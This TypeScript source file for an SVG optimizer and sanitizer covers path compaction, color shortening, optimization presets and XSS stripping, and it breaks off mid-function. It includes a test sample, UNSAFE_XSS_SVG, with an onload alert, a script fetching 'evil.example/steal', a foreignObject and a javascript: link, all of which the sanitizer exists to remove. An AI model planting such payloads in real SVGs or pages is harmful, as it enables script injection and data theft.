export type SvgPresetId = 'strict-minify' | 'current-color' | 'responsive' | 'accessible' | 'prettify';

export interface SvgOptimizeOptions {
  stripXmlDeclaration?: boolean;
  stripMetadata?: boolean;
  preserveTitleDesc?: boolean;
  stripComments?: boolean;
  removeHidden?: boolean;
  removeEmptyContainers?: boolean;
  collapseGroups?: boolean;
  removeDefaultAttrs?: boolean;
  cleanupIdsAndDefs?: boolean;
  shortenColors?: boolean;
  compactPaths?: boolean;
  convertShapesToPath?: boolean;
  convertToCurrentColor?: boolean;
  responsiveViewBox?: boolean;
  sanitizeXss?: boolean;
  prettify?: boolean;
  precision?: number;
  colorMap?: Record<string, string>;
}

export interface SvgPassReport {
  id: string;
  label: string;
  detail: string;
  count: number;
}

export interface SvgColorToken {
  color: string;
  normalized: string;
  count: number;
  sources: string[];
}

export interface SvgAuditWarning {
  level: 'security' | 'warn' | 'info';
  message: string;
}

export interface SvgViewBoxInfo {
  x: number;
  y: number;
  width: number;
  height: number;
}

export interface SvgOptimizeStats {
  elementsBefore: number;
  elementsAfter: number;
  pathCount: number;
  pathCommands: number;
  maxDepth: number;
  defsRemoved: number;
  hiddenRemoved: number;
  groupsCollapsed: number;
  defaultAttrsRemoved: number;
  colorsShortened: number;
  shapesConverted: number;
  securityIssuesFixed: number;
}

export interface SvgOptimizeResult {
  optimized: string;
  beforeBytes: number;
  afterBytes: number;
  gzipEstimatedBytes: number;
  savedPercent: number;
  dataUri: string;
  base64DataUri: string;
  viewBox: SvgViewBoxInfo | null;
  widthAttr: string;
  heightAttr: string;
  stats: SvgOptimizeStats;
  breakdown: SvgPassReport[];
  colors: SvgColorToken[];
  warnings: SvgAuditWarning[];
}

export interface SvgSpriteItemInput {
  id: string;
  name: string;
  rawSvg: string;
}

export interface SvgSpriteItemResult {
  id: string;
  name: string;
  beforeBytes: number;
  afterBytes: number;
  savedPercent: number;
  viewBox: string;
  dataUri: string;
  optimizedSvg: string;
  error?: string;
}

export interface SvgSpriteResult {
  spriteSvg: string;
  usageSnippet: string;
  totalBeforeBytes: number;
  totalAfterBytes: number;
  spriteBytes: number;
  items: SvgSpriteItemResult[];
}

export const SAMPLE_SVG = `<?xml version="1.0" encoding="UTF-8"?>
<!-- Generator: Designer Pro 24.0 -->
<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" viewBox="0 0 64.0000 64.0000" width="64" height="64">
  <title>Shield Logo</title>
  <desc>Generated icon layer</desc>
  <metadata>Copyright Example</metadata>
  <g id="Layer_1" data-name="Layer 1">
    <path d="M 32.0000 4.0000 L 56.0000 14.0000 V 32.0000 C 56.0000 46.5000 45.2500 57.1250 32.0000 60.0000 C 18.7500 57.1250 8.0000 46.5000 8.0000 32.0000 V 14.0000 Z" fill="#6366f1" />
    <path d="M 24.0000 32.0000 L 30.0000 38.0000 L 42.0000 26.0000" stroke="#ffffff" stroke-width="4" fill="none" stroke-linecap="round" stroke-linejoin="round" />
  </g>
</svg>`;

export const BLOATED_FIGMA_SVG = `<?xml version="1.0" encoding="utf-8"?>
<!-- Created with Figma / Inkscape -->
<!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" "http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd">
<svg version="1.1" xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" xmlns:inkscape="http://www.inkscape.org/namespaces/inkscape" width="64px" height="64px" viewBox="0 0 64 64">
  <title>Analytics Spark</title>
  <metadata>Exported 2026</metadata>
  <defs>
    <linearGradient id="unusedGrad" x1="0" y1="0" x2="1" y2="1">
      <stop offset="0%" stop-color="#ff0000"/>
      <stop offset="100%" stop-color="#0000ff"/>
    </linearGradient>
    <linearGradient id="bgGrad" x1="0" y1="0" x2="64" y2="64" gradientUnits="userSpaceOnUse">
      <stop offset="0%" stop-color="#4f46e5"/>
      <stop offset="100%" stop-color="#06b6d4"/>
    </linearGradient>
  </defs>
  <g id="wrapper" opacity="1">
    <g inkscape:label="Main">
      <rect x="4.000" y="4.000" width="56.000" height="56.000" rx="14.000" fill="url(#bgGrad)" fill-opacity="1" stroke-miterlimit="4" />
      <rect x="0" y="0" width="10" height="10" display="none" fill="#ff0000" />
      <path d="M 16.000 42.000 L 26.000 30.000 L 35.000 37.000 L 48.000 20.000" stroke="#ffffff" stroke-width="4.000px" stroke-linecap="round" stroke-linejoin="round" fill="none" />
      <circle cx="48.0000" cy="20.0000" r="3.5000" fill="#facc15" />
    </g>
    <g id="empty-layer"></g>
  </g>
</svg>`;

export const UNSAFE_XSS_SVG = `<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 64 64" onload="alert('xss')">
  <script>fetch('https://evil.example/steal')</script>
  <foreignObject width="64" height="64"><div>Unsafe HTML</div></foreignObject>
  <a href="javascript:alert(1)">
    <rect x="8" y="8" width="48" height="48" rx="10" fill="#ef4444" />
  </a>
  <path d="M 24 24 L 40 40 M 40 24 L 24 40" stroke="#ffffff" stroke-width="4" stroke-linecap="round" />
</svg>`;

export const SVG_OPTIMIZE_PRESETS: Record<SvgPresetId, { label: string; summary: string; options: SvgOptimizeOptions }> = {
  'strict-minify': {
    label: 'Strict Minify',
    summary: 'Smallest byte size: strips metadata, unused defs, groups & compacts path decimals.',
    options: {
      stripXmlDeclaration: true,
      stripMetadata: true,
      preserveTitleDesc: false,
      stripComments: true,
      removeHidden: true,
      removeEmptyContainers: true,
      collapseGroups: true,
      removeDefaultAttrs: true,
      cleanupIdsAndDefs: true,
      shortenColors: true,
      compactPaths: true,
      convertShapesToPath: false,
      convertToCurrentColor: false,
      responsiveViewBox: false,
      sanitizeXss: true,
      prettify: false,
      precision: 2,
    },
  },
  'current-color': {
    label: 'UI Icon (currentColor)',
    summary: 'Replaces solid colors with currentColor & removes fixed width/height for icon systems.',
    options: {
      stripXmlDeclaration: true,
      stripMetadata: true,
      preserveTitleDesc: false,
      stripComments: true,
      removeHidden: true,
      removeEmptyContainers: true,
      collapseGroups: true,
      removeDefaultAttrs: true,
      cleanupIdsAndDefs: true,
      shortenColors: true,
      compactPaths: true,
      convertShapesToPath: true,
      convertToCurrentColor: true,
      responsiveViewBox: true,
      sanitizeXss: true,
      prettify: false,
      precision: 2,
    },
  },
  responsive: {
    label: 'Responsive viewBox',
    summary: 'Derives viewBox if missing and strips width/height so CSS scales the SVG cleanly.',
    options: {
      stripXmlDeclaration: true,
      stripMetadata: true,
      preserveTitleDesc: false,
      stripComments: true,
      removeHidden: true,
      removeEmptyContainers: true,
      collapseGroups: true,
      removeDefaultAttrs: true,
      cleanupIdsAndDefs: true,
      shortenColors: true,
      compactPaths: true,
      convertShapesToPath: false,
      convertToCurrentColor: false,
      responsiveViewBox: true,
      sanitizeXss: true,
      prettify: false,
      precision: 2,
    },
  },
  accessible: {
    label: 'Accessible SVG',
    summary: 'Preserves <title> & <desc> while compacting paths, defs & whitespace.',
    options: {
      stripXmlDeclaration: true,
      stripMetadata: true,
      preserveTitleDesc: true,
      stripComments: true,
      removeHidden: true,
      removeEmptyContainers: true,
      collapseGroups: true,
      removeDefaultAttrs: true,
      cleanupIdsAndDefs: true,
      shortenColors: true,
      compactPaths: true,
      convertShapesToPath: false,
      convertToCurrentColor: false,
      responsiveViewBox: false,
      sanitizeXss: true,
      prettify: false,
      precision: 2,
    },
  },
  prettify: {
    label: 'Prettify XML',
    summary: 'Cleans bloat & formats indented multi-line SVG markup for easy code review.',
    options: {
      stripXmlDeclaration: true,
      stripMetadata: true,
      preserveTitleDesc: true,
      stripComments: false,
      removeHidden: true,
      removeEmptyContainers: true,
      collapseGroups: false,
      removeDefaultAttrs: true,
      cleanupIdsAndDefs: true,
      shortenColors: true,
      compactPaths: false,
      convertShapesToPath: false,
      convertToCurrentColor: false,
      responsiveViewBox: false,
      sanitizeXss: true,
      prettify: true,
      precision: 2,
    },
  },
};

type XmlNode =
  | { type: 'element'; tag: string; attrs: { name: string; value: string }[]; children: XmlNode[]; selfClosing?: boolean }
  | { type: 'text'; value: string }
  | { type: 'comment'; value: string }
  | { type: 'cdata'; value: string };

const CSS_SHORT_NAMES: Record<string, string> = {
  '#ff0000': 'red',
  '#0000ff': 'blue',
  '#008000': 'green',
  '#808080': 'gray',
  '#000080': 'navy',
  '#008080': 'teal',
  '#800000': 'maroon',
  '#800080': 'purple',
  '#c0c0c0': 'silver',
  '#ffa500': 'orange',
  '#ffd700': 'gold',
  '#ffc0cb': 'pink',
  '#f5f5dc': 'beige',
  '#f0ffff': 'azure',
  '#f5deb3': 'wheat',
  '#a52a2a': 'brown',
  '#ff7f50': 'coral',
  '#dc143c': 'crimson',
  '#4b0082': 'indigo',
  '#f0e68c': 'khaki',
  '#00ff00': 'lime',
  '#fa8072': 'salmon',
  '#d2b48c': 'tan',
  '#ff6347': 'tomato',
  '#ee82ee': 'violet',
  '#fffff0': 'ivory',
  '#faf0e6': 'linen',
  '#ffe4e1': 'mistyrose',
  '#fdf5e6': 'oldlace',
  '#da70d6': 'orchid',
  '#cd853f': 'peru',
  '#dda0dd': 'plum',
  '#a0522d': 'sienna',
  '#87ceeb': 'skyblue',
  '#fffafa': 'snow',
  '#d8bfd8': 'thistle',
};

const COLOR_ATTRS = new Set(['fill', 'stroke', 'stop-color', 'flood-color', 'lighting-color', 'color']);
const CONTAINER_TAGS = new Set(['g', 'defs', 'symbol', 'switch', 'clipPath', 'mask', 'a']);
const DEFAULT_ATTR_VALUES: Record<string, string[]> = {
  opacity: ['1', '1.0'],
  'fill-opacity': ['1', '1.0'],
  'stroke-opacity': ['1', '1.0'],
  'stop-opacity': ['1', '1.0'],
  'stroke-dashoffset': ['0', '0px'],
  'stroke-miterlimit': ['4', '4.0'],
  'stroke-width': ['1'],
  'fill-rule': ['nonzero'],
  'clip-rule': ['nonzero'],
  display: ['inline'],
  visibility: ['visible'],
  overflow: ['visible'],
  'stroke-linecap': ['butt'],
  'stroke-linejoin': ['miter'],
  'font-style': ['normal'],
  'font-weight': ['normal', '400'],
};

const SVG_ATTR_TO_REACT: Record<string, string> = {
  class: 'className',
  for: 'htmlFor',
  tabindex: 'tabIndex',
  'xmlns:xlink': 'xmlnsXlink',
  'xlink:href': 'xlinkHref',
  'fill-opacity': 'fillOpacity',
  'fill-rule': 'fillRule',
  'clip-rule': 'clipRule',
  'clip-path': 'clipPath',
  'stroke-width': 'strokeWidth',
  'stroke-linecap': 'strokeLinecap',
  'stroke-linejoin': 'strokeLinejoin',
  'stroke-dasharray': 'strokeDasharray',
  'stroke-dashoffset': 'strokeDashoffset',
  'stroke-miterlimit': 'strokeMiterlimit',
  'stroke-opacity': 'strokeOpacity',
  'stop-color': 'stopColor',
  'stop-opacity': 'stopOpacity',
  'flood-color': 'floodColor',
  'flood-opacity': 'floodOpacity',
  'lighting-color': 'lightingColor',
  'font-family': 'fontFamily',
  'font-size': 'fontSize',
  'font-weight': 'fontWeight',
  'font-style': 'fontStyle',
  'text-anchor': 'textAnchor',
  'dominant-baseline': 'dominantBaseline',
  'letter-spacing': 'letterSpacing',
  'word-spacing': 'wordSpacing',
  'color-interpolation': 'colorInterpolation',
  'color-interpolation-filters': 'colorInterpolationFilters',
  'marker-start': 'markerStart',
  'marker-mid': 'markerMid',
  'marker-end': 'markerEnd',
  'paint-order': 'paintOrder',
  'shape-rendering': 'shapeRendering',
  'vector-effect': 'vectorEffect',
  'aria-hidden': 'aria-hidden',
};

const VOID_OR_COMMON_SVG_TAGS = new Set([
  'path', 'circle', 'rect', 'line', 'polygon', 'polyline', 'ellipse',
  'stop', 'use', 'animate', 'animateTransform', 'set', 'feOffset', 'feGaussianBlur',
]);

function roundNum(num: number, precision: number): string {
  if (!Number.isFinite(num)) return String(num);
  const rounded = Number(num.toFixed(precision));
  const normalized = Object.is(rounded, -0) ? 0 : rounded;
  let str = normalized.toString();
  if (str.startsWith('0.')) str = str.slice(1);
  else if (str.startsWith('-0.')) str = '-' + str.slice(2);
  return str;
}

export function normalizeHexColor(value: string, shorten: boolean): { color: string; changed: boolean } {
  const trimmed = value.trim();
  if (!trimmed.startsWith('#')) return { color: trimmed, changed: false };
  const hex = trimmed.toLowerCase();
  let six = hex;
  if (/^#[0-9a-f]{3}$/.test(hex)) {
    six = `#${hex[1]}${hex[1]}${hex[2]}${hex[2]}${hex[3]}${hex[3]}`;
  } else if (/^#[0-9a-f]{8}$/.test(hex) && hex.endsWith('ff')) {
    six = hex.slice(0, 7);
  }
  if (!shorten) {
    return { color: trimmed, changed: false };
  }
  let best = hex;
  if (/^#[0-9a-f]{6}$/.test(six)) {
    best = six;
    if (six[1] === six[2] && six[3] === six[4] && six[5] === six[6]) {
      best = `#${six[1]}${six[3]}${six[5]}`;
    }
    const named = CSS_SHORT_NAMES[six];
    if (named && named.length <= best.length) {
      best = named;
    }
  }
  return { color: best, changed: best !== trimmed };
}

function parseAttributes(raw: string): { name: string; value: string }[] {
  const attrs: { name: string; value: string }[] = [];
  const re = /([^\s=/>]+)(?:\s*=\s*(?:"([^"]*)"|'([^']*)'|([^\s"'=<>`]+)))?/g;
  let m: RegExpExecArray | null;
  while ((m = re.exec(raw)) !== null) {
    const name = m[1];
    if (!name || name === '/') continue;
    const value = m[2] ?? m[3] ?? m[4] ?? '';
    const existingIdx = attrs.findIndex(a => a.name === name);
    if (existingIdx >= 0) attrs[existingIdx].value = value;
    else attrs.push({ name, value });
  }
  return attrs;
}

function parseSvgXmlAst(raw: string): { nodes: XmlNode[]; hadXmlDecl: boolean; hadDoctype: boolean } {
  let hadXmlDecl = false;
  let hadDoctype = false;
  const cleaned = raw
    .replace(/^\uFEFF/, '')
    .replace(/<\?xml[\s\S]*?\?>/gi, () => {
      hadXmlDecl = true;
      return '';
    })
    .replace(/<!DOCTYPE[\s\S]*?>/gi, () => {
      hadDoctype = true;
      return '';
    })
    .trim();

  const root: { type: 'element'; tag: string; attrs: { name: string; value: string }[]; children: XmlNode[] } = {
    type: 'element',
    tag: '__root__',
    attrs: [],
    children: [],
  };
  const stack = [root];

  let i = 0;
  const len = cleaned.length;
  while (i < len) {
    const lt = cleaned.indexOf('<', i);
    if (lt === -1) {
      const tail = cleaned.slice(i);
      if (tail.trim()) stack[stack.length - 1].children.push({ type: 'text', value: tail });
      break;
    }
    if (lt > i) {
      const txt = cleaned.slice(i, lt);
      if (txt.trim()) stack[stack.length - 1].children.push({ type: 'text', value: txt });
    }

    if (cleaned.startsWith('<!--', lt)) {
      const end = cleaned.indexOf('-->', lt + 4);
      const stop = end === -1 ? len : end + 3;
      const body = end === -1 ? cleaned.slice(lt + 4) : cleaned.slice(lt + 4, end);
      stack[stack.length - 1].children.push({ type: 'comment', value: body });
      i = stop;
      continue;
    }

    if (cleaned.startsWith('<![CDATA[', lt)) {
      const end = cleaned.indexOf(']]>', lt + 9);
      const stop = end === -1 ? len : end + 3;
      const body = end === -1 ? cleaned.slice(lt + 9) : cleaned.slice(lt + 9, end);
      stack[stack.length - 1].children.push({ type: 'cdata', value: body });
      i = stop;
      continue;
    }

    if (cleaned.startsWith('<?', lt)) {
      const end = cleaned.indexOf('?>', lt + 2);
      i = end === -1 ? len : end + 2;
      continue;
    }

    // Find tag closing `>` outside quotes
    let j = lt + 1;
    let quote: string | null = null;
    while (j < len) {
      const ch = cleaned[j];
      if (quote) {
        if (ch === quote) quote = null;
      } else if (ch === '"' || ch === "'") {
        quote = ch;
      } else if (ch === '>') {
        break;
      }
      j++;
    }
    if (j >= len) {
      throw new Error('Malformed SVG markup: unclosed tag bracket.');
    }

    const inner = cleaned.slice(lt + 1, j).trim();
    i = j + 1;

    if (!inner) continue;
    if (inner.startsWith('/')) {
      const closeTag = inner.slice(1).trim();
      for (let k = stack.length - 1; k >= 1; k--) {
        if (stack[k].tag === closeTag) {
          stack.length = k;
          break;
        }
      }
      continue;
    }

    const selfClosing = inner.endsWith('/');
    const body = selfClosing ? inner.slice(0, -1).trim() : inner;
    const spaceMatch = /^([^\s/]+)([\s\S]*)$/.exec(body);
    if (!spaceMatch) continue;
    const tag = spaceMatch[1];
    const attrs = parseAttributes(spaceMatch[2] || '');
    const elem: XmlNode = { type: 'element', tag, attrs, children: [], selfClosing };
    stack[stack.length - 1].children.push(elem);
    if (!selfClosing) {
      stack.push(elem);
    }
  }

  return { nodes: root.children, hadXmlDecl, hadDoctype };
}

export function compactPathData(d: string, precision: number, compactSyntax: boolean): { d: string; commandCount: number } {
  // Tokenize SVG path commands and numbers (handles compact commands like M10-20A5 5 0 0110 20)
  const cmdRe = /([a-zA-Z])|([-+]?(?:\d*\.\d+|\d+\.?)(?:[eE][-+]?\d+)?)/g;
  const tokens: { kind: 'cmd' | 'num'; raw: string }[] = [];
  let m: RegExpExecArray | null;
  while ((m = cmdRe.exec(d)) !== null) {
    if (m[1]) tokens.push({ kind: 'cmd', raw: m[1] });
    else if (m[2]) tokens.push({ kind: 'num', raw: m[2] });
  }

  if (tokens.length === 0) return { d: d.trim(), commandCount: 0 };

  let commandCount = 0;
  let lastCmd = '';
  const parts: string[] = [];

  for (let idx = 0; idx < tokens.length; idx++) {
    const tok = tokens[idx];
    if (tok.kind === 'cmd') {
      commandCount++;
      const cmd = tok.raw;
      // Drop repeated L/l or repeated M (subsequent pairs after M are treated as L; repeated L is redundant)
      const isRepeatable =
        compactSyntax &&
        ((cmd === lastCmd && !['M', 'm', 'Z', 'z'].includes(cmd)) ||
          (lastCmd === 'M' && cmd === 'L') ||
          (lastCmd === 'm' && cmd === 'l'));
      if (!isRepeatable) {
        parts.push(cmd);
      }
      lastCmd = cmd;
    } else {
      const n = Number(tok.raw);
      const formatted = Number.isFinite(n) ? roundNum(n, precision) : tok.raw;
      if (parts.length > 0) {
        const prev = parts[parts.length - 1];
        const prevIsCmd = /^[a-zA-Z]$/.test(prev);
        if (compactSyntax) {
          if (prevIsCmd) {
            parts.push(formatted);
          } else if (formatted.startsWith('-')) {
            parts.push(formatted);
          } else if (formatted.startsWith('.') && prev.includes('.')) {
            parts.push(formatted);
          } else {
            parts.push(' ' + formatted);
          }
        } else {
          parts.push(' ' + formatted);
        }
      } else {
        parts.push(formatted);
      }
    }
  }

  return { d: parts.join('').trim(), commandCount };
}

function tryConvertShapeToPath(el: Extract<XmlNode, { type: 'element' }>, precision: number): boolean {
  const getNum = (name: string, fallback = 0): number | null => {
    const attr = el.attrs.find(a => a.name === name);
    if (!attr) return fallback;
    const val = attr.value.trim().replace(/px$/i, '');
    if (!/^[-+]?(?:\d*\.\d+|\d+\.?)$/.test(val)) return null;
    return Number(val);
  };

  let d: string | null = null;
  if (el.tag === 'line') {
    const x1 = getNum('x1');
    const y1 = getNum('y1');
    const x2 = getNum('x2');
    const y2 = getNum('y2');
    if (x1 !== null && y1 !== null && x2 !== null && y2 !== null) {
      d = `M${roundNum(x1, precision)} ${roundNum(y1, precision)}L${roundNum(x2, precision)} ${roundNum(y2, precision)}`;
      el.attrs = el.attrs.filter(a => !['x1', 'y1', 'x2', 'y2'].includes(a.name));
    }
  } else if (el.tag === 'rect') {
    const rx = getNum('rx');
    const ry = getNum('ry');
    // Keep rounded rects unless rx=ry=0 so arcs don't bloat size
    if ((rx === 0 || rx === null) && (ry === 0 || ry === null)) {
      const x = getNum('x');
      const y = getNum('y');
      const w = getNum('width');
      const h = getNum('height');
      if (x !== null && y !== null && w !== null && h !== null && w >= 0 && h >= 0) {
        d = `M${roundNum(x, precision)} ${roundNum(y, precision)}h${roundNum(w, precision)}v${roundNum(h, precision)}h${roundNum(-w, precision)}z`;
        el.attrs = el.attrs.filter(a => !['x', 'y', 'width', 'height', 'rx', 'ry'].includes(a.name));
      }
    }
  } else if (el.tag === 'polygon' || el.tag === 'polyline') {
    const ptsAttr = el.attrs.find(a => a.name === 'points');
    if (ptsAttr) {
      const nums = (ptsAttr.value.match(/[-+]?(?:\d*\.\d+|\d+\.?)/g) || []).map(Number);
      if (nums.length >= 4 && nums.length % 2 === 0) {
        const segs: string[] = [`M${roundNum(nums[0], precision)} ${roundNum(nums[1], precision)}`];
        for (let idx = 2; idx < nums.length; idx += 2) {
          segs.push(`L${roundNum(nums[idx], precision)} ${roundNum(nums[idx + 1], precision)}`);
        }
        if (el.tag === 'polygon') segs.push('z');
        d = segs.join('');
        el.attrs = el.attrs.filter(a => a.name !== 'points');
      }
    }
  } else if (el.tag === 'circle') {
    const cx = getNum('cx');
    const cy = getNum('cy');
    const r = getNum('r');
    if (cx !== null && cy !== null && r !== null && r > 0) {
      const leftX = roundNum(cx - r, precision);
      const cyStr = roundNum(cy, precision);
      const rStr = roundNum(r, precision);
      const twoR = roundNum(r * 2, precision);
      const negTwoR = roundNum(-r * 2, precision);
      d = `M${leftX} ${cyStr}a${rStr} ${rStr} 0 1 0 ${twoR} 0a${rStr} ${rStr} 0 1 0 ${negTwoR} 0`;
      el.attrs = el.attrs.filter(a => !['cx', 'cy', 'r'].includes(a.name));
    }
  }

  if (!d) return false;
  el.tag = 'path';
  el.attrs.unshift({ name: 'd', value: d });
  return true;
}

function escapeAttrValue(val: string): string {
  return val.replace(/&/g, '&amp;').replace(/"/g, '&quot;');
}

function serializeNodes(nodes: XmlNode[], prettify: boolean, depth: number): string {
  const indent = prettify ? '  '.repeat(depth) : '';
  const pieces: string[] = [];

  for (const node of nodes) {
    if (node.type === 'comment') {
      pieces.push(`${indent}<!--${node.value}-->`);
      continue;
    }
    if (node.type === 'cdata') {
      pieces.push(`${indent}<![CDATA[${node.value}]]>`);
      continue;
    }
    if (node.type === 'text') {
      const trimmed = node.value.trim();
      if (trimmed) pieces.push(prettify ? `${indent}${trimmed}` : trimmed);
      continue;
    }

    const attrStr = node.attrs
      .map(a => (a.value === '' && !['d', 'alt', 'viewBox'].includes(a.name) ? ` ${a.name}` : ` ${a.name}="${escapeAttrValue(a.value)}"`))
      .join('');

    const hasChildren = node.children.length > 0;
    if (!hasChildren) {
      const space = prettify && VOID_OR_COMMON_SVG_TAGS.has(node.tag) ? ' ' : '';
      pieces.push(`${indent}<${node.tag}${attrStr}${space}/>`);
      continue;
    }

    // Inline text-only short elements cleanly even when prettified
    if (node.children.every(c => c.type === 'text' || c.type === 'cdata')) {
      const inner = node.children
        .map(c => (c.type === 'text' ? c.value.trim() : `<![CDATA[${c.value}]]>`))
        .join('');
      pieces.push(`${indent}<${node.tag}${attrStr}>${inner}</${node.tag}>`);
      continue;
    }

    if (prettify) {
      const inner = serializeNodes(node.children, true, depth + 1);
      pieces.push(`${indent}<${node.tag}${attrStr}>\n${inner}\n${indent}</${node.tag}>`);
    } else {
      const inner = serializeNodes(node.children, false, depth + 1);
      pieces.push(`<${node.tag}${attrStr}>${inner}</${node.tag}>`);
    }
  }

  return prettify ? pieces.join('\n') : pieces.join('');
}

function parseViewBox(attrVal: string | undefined): SvgViewBoxInfo | null {
  if (!attrVal) return null;
  const nums = (attrVal.trim().match(/[-+]?(?:\d*\.\d+|\d+\.?)/g) || []).map(Number);
  if (nums.length !== 4 || nums.some(n => !Number.isFinite(n))) return null;
  return { x: nums[0], y: nums[1], width: nums[2], height: nums[3] };
}

function estimateGzipSize(text: string): number {
  const bytes = new TextEncoder().encode(text);
  if (bytes.length === 0) return 0;
  // Heuristic calibrated for typical XML/SVG deflate compression + gzip header/trailer (18 B)
  const seen = new Set<string>();
  for (let i = 0; i <= bytes.length - 3; i++) {
    seen.add(`${bytes[i]},${bytes[i + 1]},${bytes[i + 2]}`);
  }
  const uniqueRatio = bytes.length > 10 ? Math.min(1, seen.size / Math.max(1, bytes.length - 2)) : 1;
  return Math.max(24, Math.round(18 + bytes.length * (0.28 + 0.42 * uniqueRatio)));
}

function encodeBase64Utf8(text: string): string {
  const bytes = new TextEncoder().encode(text);
  let binary = '';
  for (let i = 0; i < bytes.length; i += 0x8000) {
    binary += String.fromCharCode(...bytes.subarray(i, i + 0x8000));
  }
  if (typeof btoa === 'function') return btoa(binary);
  return '';
}

function collectReferencedIds(nodes: XmlNode[]): Set<string> {
  const refs = new Set<string>();
  const scanStr = (val: string) => {
    const urlMatches = val.matchAll(/url\(\s*['"]?#([^)'"\s]+)['"]?\s*\)/g);
    for (const m of urlMatches) refs.add(m[1]);
    if (val.startsWith('#') && val.length > 1) refs.add(val.slice(1));
  };
  const walk = (list: XmlNode[]) => {
    for (const n of list) {
      if (n.type === 'element') {
        for (const a of n.attrs) scanStr(a.value);
        walk(n.children);
      } else if (n.type === 'text' || n.type === 'cdata') {
        scanStr(n.value);
      }
    }
  };
  walk(nodes);
  return refs;
}

export function optimizeSvg(rawSvg: string, opts: SvgOptimizeOptions = {}): SvgOptimizeResult {
  const beforeBytes = new TextEncoder().encode(rawSvg).length;
  const trimmed = rawSvg.trim();
  if (!trimmed || !/<svg\b/i.test(trimmed)) {
    throw new Error('Paste a valid <svg> document first.');
  }

  const precision = Math.min(5, Math.max(0, Math.round(opts.precision ?? 2)));
  const stripXmlDeclaration = opts.stripXmlDeclaration !== false;
  const stripMetadata = opts.stripMetadata !== false;
  const preserveTitleDesc = opts.preserveTitleDesc === true;
  const stripComments = opts.stripComments !== false;
  const removeHidden = opts.removeHidden !== false;
  const removeEmptyContainers = opts.removeEmptyContainers !== false;
  const collapseGroups = opts.collapseGroups !== false;
  const removeDefaultAttrs = opts.removeDefaultAttrs !== false;
  const cleanupIdsAndDefs = opts.cleanupIdsAndDefs !== false;
  const shortenColors = opts.shortenColors !== false;
  const compactPaths = opts.compactPaths !== false;
  const convertShapesToPath = opts.convertShapesToPath === true;
  const convertToCurrentColor = opts.convertToCurrentColor === true;
  const responsiveViewBox = opts.responsiveViewBox === true;
  const sanitizeXss = opts.sanitizeXss !== false;
  const prettify = opts.prettify === true;
  const colorMap = opts.colorMap ?? {};

  const parsed = parseSvgXmlAst(trimmed);
  const svgRoot = parsed.nodes.find(
    (n): n is Extract<XmlNode, { type: 'element' }> => n.type === 'element' && n.tag.toLowerCase() === 'svg'
  );
  if (!svgRoot) {
    throw new Error('Could not find a root <svg> element.');
  }

  const warnings: SvgAuditWarning[] = [];
  const stats: SvgOptimizeStats = {
    elementsBefore: 0,
    elementsAfter: 0,
    pathCount: 0,
    pathCommands: 0,
    maxDepth: 0,
    defsRemoved: 0,
    hiddenRemoved: 0,
    groupsCollapsed: 0,
    defaultAttrsRemoved: 0,
    colorsShortened: 0,
    shapesConverted: 0,
    securityIssuesFixed: 0,
  };
  let commentsRemoved = 0;
  let metadataRemoved = 0;
  let pathsCompacted = 0;
  let vendorAttrsRemoved = 0;

  // Count initial elements
  const countElements = (list: XmlNode[]): number =>
    list.reduce((acc, n) => acc + (n.type === 'element' ? 1 + countElements(n.children) : 0), 0);
  stats.elementsBefore = countElements([svgRoot]);

  const numericAttrRound = (val: string, stripPx: boolean): string => {
    let out = val.trim();
    if (stripPx) {
      out = out.replace(/([-+]?(?:\d*\.\d+|\d+\.?))px\b/gi, '$1');
    }
    out = out.replace(/([-+]?\d*\.\d{2,})/g, m => {
      const n = Number(m);
      return Number.isFinite(n) ? roundNum(n, precision) : m;
    });
    return out;
  };

  // Detect security issues before sanitizing
  const checkXss = (el: Extract<XmlNode, { type: 'element' }>): boolean => {
    if (['script', 'foreignObject'].includes(el.tag)) {
      stats.securityIssuesFixed++;
      if (!sanitizeXss) {
        warnings.push({ level: 'security', message: `Unsafe <${el.tag}> element detected in SVG.` });
      }
      return sanitizeXss;
    }
    return false;
  };

  // Walk AST for cleaning & transforming nodes
  const transformNodes = (nodes: XmlNode[], insideDefs = false): XmlNode[] => {
    const out: XmlNode[] = [];
    for (const node of nodes) {
      if (node.type === 'comment') {
        if (stripComments) {
          commentsRemoved++;
          continue;
        }
        out.push(node);
        continue;
      }
      if (node.type === 'text' || node.type === 'cdata') {
        if (node.type === 'text' && !node.value.trim()) continue;
        out.push(node);
        continue;
      }

      if (checkXss(node)) continue;

      // Strip metadata/title/desc
      const lowerTag = node.tag.toLowerCase();
      if (stripMetadata) {
        if (lowerTag === 'metadata' || (!preserveTitleDesc && (lowerTag === 'title' || lowerTag === 'desc'))) {
          metadataRemoved++;
          continue;
        }
        if (lowerTag.startsWith('sodipodi:') || lowerTag.startsWith('inkscape:') || lowerTag.startsWith('i:')) {
          metadataRemoved++;
          continue;
        }
      }

      // Remove hidden nodes
      const displayAttr = node.attrs.find(a => a.name === 'display')?.value.trim();
      const visibilityAttr = node.attrs.find(a => a.name === 'visibility')?.value.trim();
      const opacityAttr = node.attrs.find(a => a.name === 'opacity')?.value.trim();
      const isZeroOpacity = opacityAttr !== undefined && Number(opacityAttr) === 0;
      const isHidden = displayAttr === 'none' || visibilityAttr === 'hidden' || isZeroOpacity;
      if (removeHidden && !insideDefs && isHidden) {
        stats.hiddenRemoved++;
        continue;
      }

      // Clean attributes
      const nextAttrs: { name: string; value: string }[] = [];
      for (const attr of node.attrs) {
        const lowerAttr = attr.name.toLowerCase();
        // Security: on* handlers & javascript: links
        if (/^on[a-z]+$/i.test(attr.name) || ((lowerAttr === 'href' || lowerAttr === 'xlink:href') && /^\s*javascript:/i.test(attr.value))) {
          stats.securityIssuesFixed++;
          if (sanitizeXss) continue;
          warnings.push({ level: 'security', message: `Unsafe ${attr.name} attribute detected.` });
        }

        // Vendor & editor attributes
        if (
          stripMetadata &&
          (lowerAttr === 'data-name' ||
            lowerAttr.startsWith('inkscape:') ||
            lowerAttr.startsWith('sodipodi:') ||
            lowerAttr.startsWith('xmlns:inkscape') ||
            lowerAttr.startsWith('xmlns:sodipodi') ||
            lowerAttr.startsWith('xmlns:sketch') ||
            lowerAttr.startsWith('xmlns:i') ||
            lowerAttr.startsWith('sketch:') ||
            (lowerAttr === 'version' && lowerTag === 'svg') ||
            (lowerAttr === 'xml:space' && lowerTag === 'svg'))
        ) {
